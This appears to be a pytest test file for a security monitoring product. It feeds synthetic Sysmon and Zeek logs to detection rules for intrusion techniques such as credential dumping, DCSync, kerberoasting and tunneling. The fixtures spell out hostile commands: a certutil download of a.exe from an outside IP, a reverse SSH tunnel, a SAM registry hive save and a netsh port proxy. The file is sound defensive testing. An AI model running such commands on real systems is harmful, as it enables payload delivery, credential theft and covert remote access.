# ruff: noqa: E501  (Sysmon and Zeek fixture records are kept one per line)
import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

from conftest import Client, member, requires_db

pytestmark = requires_db

FIXTURES = Path(__file__).parent / "fixtures"
DAY = datetime(2025, 12, 12, tzinfo=UTC)
WINDOW = {"start": DAY.isoformat(), "end": (DAY + timedelta(days=1)).isoformat()}


def _sysmon(event_id: int, minute: int, computer: str = "SRV-01.corp.test", **data: str) -> str:
    ts = DAY + timedelta(hours=14, minutes=minute)
    return json.dumps(
        {
            "@timestamp": ts.isoformat().replace("+00:00", "Z"),
            "winlog": {
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "event_id": str(event_id),
                "computer_name": computer,
                "event_data": {"UtcTime": ts.strftime("%Y-%m-%d %H:%M:%S.000"), **data},
            },
        }
    )


def _proc(
    minute: int, guid: str, image: str, cmd: str, parent_guid: str = "", parent: str = ""
) -> str:
    return _sysmon(
        1,
        minute,
        ProcessGuid=guid,
        Image=image,
        CommandLine=cmd,
        ParentProcessGuid=parent_guid,
        ParentImage=parent,
        User="CORP\\svc-web",
    )


SYSMON_EXTRA = "\n".join(
    [
        _proc(1, "{A-1}", "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "w3wp.exe -ap DefaultAppPool", "{A-0}", "C:\\Windows\\System32\\svchost.exe"),
        _proc(2, "{A-2}", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami", "{A-1}", "C:\\Windows\\System32\\inetsrv\\w3wp.exe"),
        _proc(3, "{A-3}", "C:\\Windows\\System32\\certutil.exe", "certutil.exe -urlcache -split -f http://198.51.100.7/a.exe a.exe", "{A-2}", "C:\\Windows\\System32\\cmd.exe"),
        _proc(4, "{A-4}", "C:\\Windows\\System32\\netsh.exe", "netsh interface portproxy add v4tov4 listenport=8443 connectaddress=10.20.5.5 connectport=443", "{A-2}", "C:\\Windows\\System32\\cmd.exe"),
        _proc(5, "{A-5}", "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "ssh.exe -N -R 9000:127.0.0.1:3389 user@203.0.113.20", "{A-2}", "C:\\Windows\\System32\\cmd.exe"),
        _proc(6, "{A-6}", "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "ssh.exe admin@10.0.0.5", "{A-2}", "C:\\Windows\\System32\\cmd.exe"),
        _proc(7, "{A-7}", "C:\\Windows\\System32\\reg.exe", "reg.exe save HKLM\\SAM C:\\Temp\\sam.save", "{A-2}", "C:\\Windows\\System32\\cmd.exe"),
        _sysmon(10, 8, SourceProcessGUID="{A-8}", SourceImage="C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1010"),
        _sysmon(10, 9, SourceProcessGUID="{A-9}", SourceImage="C:\\Temp\\tool.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1000"),
        _sysmon(3, 10, ProcessGuid="{A-3}", Image="C:\\Windows\\System32\\certutil.exe", Protocol="tcp", Initiated="true", SourceIp="10.20.1.30", SourcePort="50123", DestinationIp="198.51.100.7", DestinationPort="80"),
    ]
)  # fmt: skip


def _zeek(minute: int, **fields: Any) -> str:
    ts = DAY + timedelta(hours=15, minutes=minute)
    return json.dumps(
        {
            "ts": ts.timestamp(),
            "uid": f"Z{minute}{fields.get('service', fields.get('operation', ''))}",
            "id.orig_h": fields.pop("orig", "10.20.1.30"),
            "id.orig_p": 50000,
            "id.resp_h": fields.pop("resp", "10.20.0.10"),
            "id.resp_p": fields.pop("port", 135),
            **fields,
        }
    )


ZEEK = "\n".join(
    [
        _zeek(1, endpoint="drsuapi", operation="DRSGetNCChanges", named_pipe=""),
        _zeek(2, orig="10.20.0.11", endpoint="drsuapi", operation="DRSGetNCChanges", named_pipe=""),
        _zeek(3, endpoint="svcctl", operation="CreateServiceW", named_pipe="\\pipe\\svcctl", port=445),
        _zeek(4, endpoint="svcctl", operation="OpenSCManagerW", named_pipe="\\pipe\\svcctl", port=445),
        *[
            _zeek(10 + i, port=88, request_type="TGS", client="eve@CORP.TEST", service=f"MSSQLSvc/db{i}", cipher="rc4-hmac", success=True)
            for i in range(6)
        ],
        *[
            _zeek(20 + i, port=88, request_type="TGS", client="bob@CORP.TEST", service=f"http/web{i}", cipher="rc4-hmac", success=True)
            for i in range(2)
        ],
        _zeek(30, port=88, request_type="TGS", client="carol@CORP.TEST", service="cifs/fs1", cipher="aes256-cts-hmac-sha1-96", success=True),
    ]
)  # fmt: skip


def _push(admin: Client, token: str, body: bytes) -> None:
    r = admin.http.post(
        "/api/v1/ingest",
        content=body,
        headers={"Authorization": f"Bearer {token}", "Content-Type": "application/x-ndjson"},
    )
    assert r.status_code == 202, r.text


def _load(admin: Client, base: str) -> None:
    r = admin.post(
        f"{base}/assets",
        json={
            "name": "dc-02",
            "asset_type": "domain_controller",
            "identifiers": [{"kind": "ipv4", "value": "10.20.0.11"}],
        },
    )
    assert r.status_code == 201, r.text
    sysmon = admin.post(f"{base}/ingest-sources", json={"name": "hosts", "kind": "sysmon"}).json()
    zeek = admin.post(f"{base}/ingest-sources", json={"name": "sensor", "kind": "zeek"}).json()
    _push(admin, sysmon["token"], (FIXTURES / "sysmon_winlogbeat.ndjson").read_bytes())
    _push(admin, sysmon["token"], (FIXTURES / "sysmon_fluentbit.ndjson").read_bytes())
    _push(admin, sysmon["token"], (SYSMON_EXTRA + "\n").encode())
    _push(admin, zeek["token"], (ZEEK + "\n").encode())


def test_detection_rules_find_lotl_activity(
    api: Any, admin: Client, workspace: dict[str, Any], inline_worker: list[str]
) -> None:
    ws = workspace["id"]
    base = f"/api/v1/workspaces/{ws}"
    reviewer = member(api, admin, ws, "reviewer")
    rules = {r["id"]: r for r in reviewer.get(f"{base}/detections/rules").json()}
    assert not any(r["data_present"] for r in rules.values())
    _load(admin, base)
    assert inline_worker == ["succeeded"] * 4
    rules = {r["id"]: r for r in reviewer.get(f"{base}/detections/rules").json()}
    assert rules["dcsync"]["data_present"] and rules["lsass_access"]["data_present"]
    assert rules["lsass_access"]["techniques"] == ["T1003.001"]

    page = reviewer.get(f"{base}/detections", params={**WINDOW, "limit": 500}).json()
    hits: dict[str, list[dict[str, Any]]] = {}
    for h in page["items"]:
        hits.setdefault(h["rule"], []).append(h)
    assert set(hits) == set(rules), set(rules) - set(hits)

    office = hits["office_child_shell"]
    assert len(office) == 1 and "winword.exe started powershell.exe" in office[0]["summary"]
    assert office[0]["process_guid"] and office[0]["evidence_id"] and office[0]["record_id"]
    assert {h["computer"] for h in hits["server_child_shell"]} == {"srv-01.corp.test"}
    commands = " ".join(h["summary"] for h in hits["lolbin_command"])
    assert "-urlcache" in commands and "-enc" in commands
    assert any(
        h["level"] == "high" and "198.51.100.7" in h["summary"] for h in hits["lolbin_network"]
    )
    lsass = hits["lsass_access"]
    assert len(lsass) == 1 and "powershell.exe" in lsass[0]["summary"]  # not MsMpEng, not 0x1000
    creds = " ".join(h["summary"] for h in hits["credential_store_copy"])
    assert "ntds.dit" in creds and "save HKLM\\SAM" in creds
    assert len(hits["port_proxy"]) == 2  # the registry change and the netsh command
    ssh = hits["ssh_tunnel"]
    assert len(ssh) == 1 and "-R 9000" in ssh[0]["summary"]
    dcsync = hits["dcsync"]
    assert [h["address"] for h in dcsync] == ["10.20.1.30"]  # 10.20.0.11 is a recorded DC
    assert [h["summary"].split()[2] for h in hits["remote_service"]] == ["CreateServiceW"]
    roast = hits["kerberoasting"]
    assert len(roast) == 1 and roast[0]["subject"] == "eve@corp.test" and roast[0]["count"] == 6
    assert len(roast[0]["related"]) == 5
    assert page["by_rule"]["port_proxy"] == 2

    only_high = reviewer.get(f"{base}/detections", params={**WINDOW, "level": "medium"}).json()
    assert {h["rule"] for h in only_high["items"]} <= {
        "lolbin_network",
        "ssh_tunnel",
        "remote_service",
    }
    one = reviewer.get(f"{base}/detections", params={**WINDOW, "rule": ["dcsync"]}).json()
    assert one["total"] == 1
    assert (
        reviewer.get(f"{base}/detections", params={**WINDOW, "rule": ["nope"]}).status_code == 422
    )
    empty = reviewer.get(
        f"{base}/detections",
        params={"start": (DAY - timedelta(days=2)).isoformat(), "end": DAY.isoformat()},
    ).json()
    assert empty["total"] == 0

    # Tuning: an expected tool on one computer, with a reason, audited.
    r = admin.post(
        f"{base}/baseline-suppressions",
        json={
            "facet": "rule:ssh_tunnel",
            "subject": "SRV-01.corp.test",
            "value": "ssh.exe",
            "reason": "Jump host tunnel, change 7781",
        },
    )
    assert r.status_code == 201, r.text
    after = reviewer.get(f"{base}/detections", params=WINDOW | {"limit": 500}).json()
    assert after["suppressed"] == 1 and "ssh_tunnel" not in after["by_rule"]
    assert (
        admin.post(
            f"{base}/baseline-suppressions",
            json={"facet": "rule:bogus", "subject": "x", "reason": "x"},
        ).status_code
        == 422
    )

    # Process chain: the certutil download, its cmd parent and w3wp grandparent, and its connection.
    tree = reviewer.get(f"{base}/traffic/process-tree", params={"process_guid": "{A-3}"}).json()
    assert tree["process"]["image"].endswith("certutil.exe")
    assert [a["image"].split("\\")[-1] for a in tree["ancestors"]] == ["w3wp.exe", "cmd.exe"]
    assert tree["missing_parent"] is True  # svchost's creation was not collected
    assert [a["kind"] for a in tree["activity"]] == ["network_connect"]
    cmd = reviewer.get(f"{base}/traffic/process-tree", params={"process_guid": "{A-2}"}).json()
    assert len(cmd["children"]) == 5


def test_detections_stay_in_their_workspace(
    api: Any, admin: Client, workspace: dict[str, Any], inline_worker: list[str]
) -> None:
    base = f"/api/v1/workspaces/{workspace['id']}"
    _load(admin, base)
    other = admin.post("/api/v1/workspaces", json={"name": "Other detections ws"}).json()
    outsider = member(api, admin, other["id"], "workspace_admin")
    obase = f"/api/v1/workspaces/{other['id']}"
    assert outsider.get(f"{base}/detections", params=WINDOW).status_code == 404
    assert outsider.get(f"{obase}/detections", params=WINDOW).json()["total"] == 0
    tree = outsider.get(f"{obase}/traffic/process-tree", params={"process_guid": "{A-3}"}).json()
    assert tree["process"] is None and tree["activity"] == []
